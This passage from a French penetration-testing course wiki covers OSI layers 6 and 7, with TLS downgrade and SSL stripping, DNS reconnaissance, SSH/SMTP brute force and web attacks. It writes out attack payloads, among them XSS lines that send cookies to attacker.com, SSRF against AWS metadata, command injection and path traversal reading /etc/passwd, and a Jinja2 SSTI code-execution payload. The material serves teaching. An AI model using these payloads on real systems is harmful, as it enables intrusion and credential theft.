Forcer une connexion HTTPS à se downgrader en HTTP. L'attaquant se met en MitM (via ARP spoofing par exemple) et répond en HTTP à la victime tout en maintenant HTTPS avec le serveur. La victime croit être sur HTTP, l'attaquant voit tout en clair.

```
Victime → [HTTP] → Attaquant → [HTTPS] → Serveur
              ↑ Attaquant intercepte tout
```

Protection : HSTS (HTTP Strict Transport Security) — le serveur déclare qu'il ne doit être contacté qu'en HTTPS.

**Downgrade Attack — POODLE, BEAST, DROWN**  
Forcer une connexion à utiliser une version TLS plus ancienne et vulnérable. L'attaquant injecte des erreurs pour faire croire aux deux parties que TLS 1.3 n'est pas supporté, les forçant à rétrograder vers TLS 1.0 (vulnérable à BEAST) ou SSL 3.0 (vulnérable à POODLE).

```bash
# Vérifier les versions TLS supportées et les suites activées
testssl.sh https://target.com

# Scanner les vulnérabilités TLS avec nmap
nmap --script ssl-enum-ciphers -p 443 target.com
nmap --script ssl-poodle -p 443 target.com
nmap --script ssl-heartbleed -p 443 target.com
```

**Heartbleed (CVE-2014-0160)**  
Bug dans OpenSSL — une extension TLS "Heartbeat" permettait de lire jusqu'à 64 Ko de mémoire du serveur par requête forgée. En bouclant, on pouvait extraire des clés privées TLS, des mots de passe, des sessions.

**Certificat forgé / Self-signed**  
En MitM, l'attaquant présente son propre certificat à la victime. Si le navigateur accepte les certificats self-signed sans avertissement (ou si l'utilisateur clique "Continuer quand même"), le MitM est transparent.

En pentest web, Burp Suite présente son propre certificat CA — c'est pour ça qu'on installe le certificat Burp dans le navigateur, pour que le navigateur lui fasse confiance.

**Comment Burp Suite intercepte HTTPS :**

```
Navigateur → [HTTPS vers Burp CA] → Burp → [HTTPS vers serveur]
                   ↑ Tu vois tout en clair dans Burp ici
```

Burp se positionne comme un "proxy de confiance" — le navigateur lui fait confiance grâce au certificat installé, et Burp maintient sa propre connexion TLS vers le vrai serveur.

### Outils pentest

| Outil | Usage |
|---|---|
| testssl.sh | Audit complet de la configuration TLS |
| SSLscan | Scan des versions et suites TLS |
| sslstrip | SSL stripping (nécessite MitM couche 2) |
| Wireshark | Analyse TLS (déchiffrement si clé disponible) |
| Burp Suite | Proxy TLS — intercepte HTTPS |
| openssl | CLI pour tests manuels TLS |

---

## 9. Couche 7 — Application

### Rôle

La couche 7, c'est le territoire où vit 90% du pentest web. C'est la couche que l'utilisateur touche directement : les navigateurs, les APIs, les emails, les DNS. Elle définit les **protocoles d'application** — le langage que parlent deux logiciels pour se comprendre.

Toutes les couches en dessous n'existent que pour que la couche 7 puisse fonctionner.

### HTTP — le protocole central

Voir le [wiki HTTP dédié](./wiki-http-burp-fondamentaux.md) pour le détail complet. Résumé des éléments couche 7 :

**Structure d'une requête :**
```
[Méthode] [Path] HTTP/[Version]
[Header]: [Valeur]
[Header]: [Valeur]
                            ← ligne vide obligatoire
[Body]
```

**Exemple complet :**
```http
POST /api/users/login HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Content-Type: application/json
Content-Length: 45
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
Cookie: session=a3f9b2c1; theme=dark

{"username": "admin", "password": "test1234"}
```

### DNS — le carnet d'adresses d'Internet

DNS (Domain Name System) tourne en couche 7 sur le port UDP/53 (TCP/53 pour les grosses réponses). Il traduit les noms de domaine en adresses IP.

```
Tu tapes : https://google.com
           ↓
1. Ton OS vérifie son cache DNS local
2. Sinon, demande au résolveur DNS de ton FAI (ou 8.8.8.8)
3. Résolveur interroge les Root Servers (.)
4. Root Servers renvoient vers les TLD servers (.com)
5. TLD servers renvoient vers les NS de google.com
6. NS de google.com répond : 142.250.74.46
           ↓
Ton navigateur se connecte à 142.250.74.46
```

**Types d'enregistrements DNS importants :**

| Type | Rôle | Exemple |
|---|---|---|
| A | Domaine → IPv4 | `google.com → 142.250.74.46` |
| AAAA | Domaine → IPv6 | `google.com → 2607:f8b0:...` |
| CNAME | Alias vers un autre domaine | `www.example.com → example.com` |
| MX | Serveur mail | `example.com → mail.example.com` |
| TXT | Texte arbitraire (SPF, DKIM, vérifications) | `v=spf1 include:...` |
| NS | Serveurs de noms autoritaires | `example.com → ns1.provider.com` |
| PTR | IP → Domaine (reverse DNS) | `142.250.74.46 → google.com` |

**DNS en reconnaissance offensive :**

```bash
# Résolution simple
nslookup target.com
dig target.com

# Tous les types d'enregistrements
dig target.com ANY

# Reverse DNS (IP → domaine)
dig -x 93.184.216.34

# Tentative de transfert de zone (récupérer tous les enregistrements d'un domaine)
dig axfr @ns1.target.com target.com
# Si le serveur est mal configuré → tu récupères toute la cartographie DNS interne

# Sous-domaine brute force
subfinder -d target.com
amass enum -d target.com
```

### SSH, FTP, SMTP — les autres protocoles couche 7

**SSH (Secure Shell — port 22)**  
Accès distant sécurisé à un shell. Utilise TLS/asymétrique pour l'authentification. En pentest : brute force d'identifiants SSH, exploitation de clés privées mal protégées, tunneling (SSH peut forwarder des ports pour traverser un réseau filtré).

```bash
# Brute force SSH
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10

# SSH tunneling (accéder à un service interne via un pivot SSH)
ssh -L 8080:192.168.10.5:80 user@192.168.1.10
# → tout ce qui va sur ton port 8080 est forwardé vers 192.168.10.5:80 via le serveur SSH
```

**SMTP (Simple Mail Transfer Protocol — port 25/587/465)**  
Protocole d'envoi d'emails. En pentest : énumération d'utilisateurs valides (commande VRFY/EXPN), open relay (si le serveur permet d'envoyer des emails à n'importe qui → spam, phishing), injection d'entêtes.

```bash
# Test manuel SMTP
nc target.com 25
EHLO attacker.com
VRFY admin@target.com     # vérifie si l'utilisateur existe
EXPN sales@target.com     # développe une liste de diffusion
```

**FTP (File Transfer Protocol — port 21)**  
Protocole de transfert de fichiers. En clair par défaut (SFTP = SSH + FTP, sécurisé). En pentest : connexion anonyme, brute force, vol de credentials en clair sur le réseau.

### Attaques et vecteurs offensifs couche 7

C'est le domaine de Burp Suite. Voici les attaques principales :

**SQL Injection (SQLi)**  
Injecter des instructions SQL dans un paramètre d'entrée pour manipuler la base de données.

```
URL vulnérable : https://target.com/user?id=1

Injection : https://target.com/user?id=1 OR 1=1--
Code SQL résultant : SELECT * FROM users WHERE id=1 OR 1=1--
→ Retourne tous les utilisateurs
```

```
Blind SQLi (pas de retour visible) :
https://target.com/user?id=1 AND SLEEP(5)--
→ Si la réponse prend 5 secondes, le serveur est vulnérable
```

**Cross-Site Scripting (XSS)**  
Injecter du JavaScript dans une page qui sera exécuté par le navigateur d'un autre utilisateur.

```html
<!-- Reflected XSS dans un paramètre de recherche -->
https://target.com/search?q=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>

<!-- Stored XSS dans un champ commentaire -->
<img src=x onerror="fetch('http://attacker.com/'+document.cookie)">
```

**CSRF (Cross-Site Request Forgery)**  
Forcer le navigateur d'une victime connectée à effectuer une requête à son insu.

```html
<!-- Page piège hébergée par l'attaquant -->
<img src="https://bank.com/transfer?amount=1000&to=attacker_account" width="0" height="0">
<!-- Si la victime est connectée à bank.com et visite cette page, le virement est effectué -->
```

**SSRF (Server-Side Request Forgery)**  
Forcer le serveur à faire des requêtes HTTP à des ressources internes auxquelles tu n'as normalement pas accès.

```
Paramètre vulnérable : https://target.com/fetch?url=https://example.com

Injection SSRF : https://target.com/fetch?url=http://169.254.169.254/latest/meta-data/
→ Accès aux métadonnées AWS EC2 en interne → vol de credentials IAM
```

**Insecure Direct Object Reference (IDOR)**  
Accéder à des ressources d'autres utilisateurs en changeant un ID dans la requête.

```
Ta facture : GET /invoices/10042
Facture d'un autre : GET /invoices/10041
→ Si le serveur ne vérifie pas que 10041 t'appartient → accès non autorisé
```

**Command Injection**  
Injecter des commandes système dans un paramètre qui est passé à un shell côté serveur.

```
Formulaire de ping : POST /ping  body: ip=8.8.8.8

Injection : ip=8.8.8.8; cat /etc/passwd
Code serveur : system("ping -c 1 " + ip) → ping -c 1 8.8.8.8; cat /etc/passwd
```

**Path Traversal**  
Traverser l'arborescence de fichiers du serveur pour accéder à des fichiers hors du répertoire web.

```
https://target.com/download?file=rapport.pdf
https://target.com/download?file=../../../../etc/passwd
https://target.com/download?file=..%2F..%2F..%2Fetc%2Fpasswd  ← encodé URL
```

**Server-Side Template Injection (SSTI)**  
Injecter du code dans un moteur de templates côté serveur.

```
Paramètre : name={{7*7}}
Réponse du serveur : Bonjour 49 !
→ Le template a évalué l'expression → escalade vers RCE

Payload Jinja2 (Python/Flask) pour RCE :
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

### Outils pentest couche 7

| Outil | Usage |
|---|---|
| Burp Suite | Proxy HTTP, scanner, fuzzer, decoder |
| SQLmap | Automatise la détection et exploitation SQLi |
| OWASP ZAP | Alternative open source à Burp |
| ffuf | Fuzzing de répertoires, paramètres, vhosts |
| gobuster | Brute force de répertoires et sous-domaines |
| nikto | Scanner de vulnérabilités web (léger) |
| wfuzz | Fuzzing HTTP avancé |
| Subfinder / Amass | Énumération de sous-domaines |
| hydra | Brute force de formulaires HTTP, SSH, FTP |

---

## 10. Le voyage d'un paquet HTTP — les 7 couches en action

Pour fixer toutes ces notions, voici ce qui se passe exactement quand tu tapes `https://target.com/login` dans ton navigateur et que tu appuies sur Entrée.

```
ÉMISSION (côté client — les couches descendent de 7 à 1)

C7 Application  : ton navigateur construit la requête HTTP
                  GET /login HTTP/1.1
                  Host: target.com

C6 Présentation : le navigateur initie un handshake TLS avec target.com
                  → échange de certificats, dérivation des clés de session
                  → la requête HTTP est chiffrée

C5 Session      : une session TCP est maintenue (keepalive)
                  → les cookies de session voyagent dans les headers

C4 Transport    : TCP découpe la requête en segments
                  → source port : 54832 (éphémère)
                  → destination port : 443
                  → numéros de séquence attribués

C3 Réseau       : chaque segment est encapsulé dans un paquet IP
                  → Source IP : 192.168.1.42
                  → Destination IP : 93.184.216.34 (target.com)
                  → TTL : 64

C2 Liaison      : les paquets IP sont encapsulés dans des trames Ethernet
                  → Destination MAC : celui de ta box (gateway)
                  → (la box va router vers internet)

C1 Physique     : les trames sont converties en signal électrique sur le câble RJ45
                  → ou en ondes radio si tu es en Wi-Fi


RÉCEPTION (côté serveur — les couches montent de 1 à 7)

C1 → détecte le signal sur l'interface réseau, lit les bits
C2 → lit la trame Ethernet, vérifie l'adresse MAC destination, enlève le header Ethernet
C3 → lit le paquet IP, vérifie l'IP destination, décrémente TTL, enlève le header IP
C4 → lit le segment TCP, vérifie le port (443), réassemble les segments, envoie ACK
C5 → identifie la session TLS/TCP active
C6 → déchiffre le contenu TLS avec la clé de session → retrouve la requête HTTP en clair
C7 → traite la requête HTTP : valide l'URL, cherche /login, exécute la logique métier

→ Le serveur génère une réponse HTTP (200 OK + formulaire de login)
→ Tout repart dans l'autre sens
```

### Où Burp Suite s'insère

```
Navigateur
    ↓ (HTTPS — Burp est déclaré comme proxy)
Burp Suite [127.0.0.1:8080]
    ↓ C6 : Burp déchiffre TLS (grâce à son CA installé dans le navigateur)
    ↓ C7 : tu vois la requête HTTP en clair, tu peux la modifier
    ↓ C6 : Burp rechiffre avec son propre TLS vers le vrai serveur
    ↓ C4→C1 : le trafic part vers internet normalement
Serveur cible
```

---

## 11. Mapping couches / outils pentest

| Couche | Outils principaux | Techniques |
|---|---|---|
| C7 Application | Burp Suite, SQLmap, ffuf, OWASP ZAP | SQLi, XSS, CSRF, SSRF, IDOR, SSTI |
| C6 Présentation | testssl.sh, sslstrip, Burp | Downgrade TLS, SSL stripping, cert forgery |
| C5 Session | Responder, CrackMapExec, Impacket | Pass-the-Hash, SMB relay, NTLM capture |
| C4 Transport | nmap, netcat, hping3, masscan | Port scan, SYN flood, TCP hijacking |
| C3 Réseau | nmap, Scapy, hping3, traceroute | IP spoofing, ICMP mapping, TTL fingerprint |
| C2 Liaison | arpspoof, Bettercap, ettercap, aircrack-ng | ARP spoofing, MitM, MAC flooding, Wi-Fi attacks |
| C1 Physique | HackRF, Flipper Zero, Rubber Ducky | Physical tap, rogue hardware, RF interception |

---

## 12. Mémo rapide

```
OSI en une phrase par couche :

C1 Physique     → "Des bits sur un câble ou dans l'air"
C2 Liaison      → "Des trames entre deux machines du même réseau (MAC)"
C3 Réseau       → "Des paquets routés entre réseaux différents (IP)"
C4 Transport    → "Des segments fiables (TCP) ou rapides (UDP), avec des ports"
C5 Session      → "Une conversation maintenue dans le temps (SMB, NetBIOS)"
C6 Présentation → "Des données encodées, compressées, chiffrées (TLS, Base64)"
C7 Application  → "Ce que l'utilisateur voit et envoie (HTTP, DNS, SSH)"
```

```
Moyen mnémotechnique anglais (de C7 à C1) :
"All People Seem To Need Data Processing"
All       = Application
People    = Presentation
Seem      = Session
To        = Transport
Need      = Network
Data      = Data Link
Processing = Physical
```

```
Réflexe pentest par erreur / symptôme :

Erreur 500 sur une requête modifiée   → C7 → SQLi ou Template Injection potentielle
Port fermé sur nmap mais service actif → C4 → firewall UDP ou TCP filtering
Certificat invalide                   → C6 → TLS mal configuré, vérifier avec testssl.sh
Hash NTLM capturé sur le réseau       → C5 → SMB relay ou Pass-the-Hash
Tout le trafic LAN visible            → C2 → ARP spoofing ou mode promiscuous actif
Ping qui ne répond pas                → C3 → ICMP bloqué, tenter nmap -Pn
```

---

## Références

* [OWASP Testing Guide v4](https://owasp.org/www-project-web-security-testing-guide/)
* [PortSwigger Web Security Academy](https://portswigger.net/web-security) — Labs gratuits par couche
* [TryHackMe — Pre-Security Path](https://tryhackme.com/path/outline/presecurity) — Networking fundamentals
* [nmap.org — Reference Guide](https://nmap.org/book/man.html)
* [RFC 793 — TCP](https://tools.ietf.org/html/rfc793)
* [RFC 791 — IP](https://tools.ietf.org/html/rfc791)
* [RFC 8446 — TLS 1.3](https://tools.ietf.org/html/rfc8446)
* [HackTricks — Network Services Pentesting](https://book.hacktricks.xyz/network-services-pentesting)

---

*Wiki maintenu dans le cadre de la formation Jedha Cybersécurité (Fullstack, RNCP Niveau 6).*
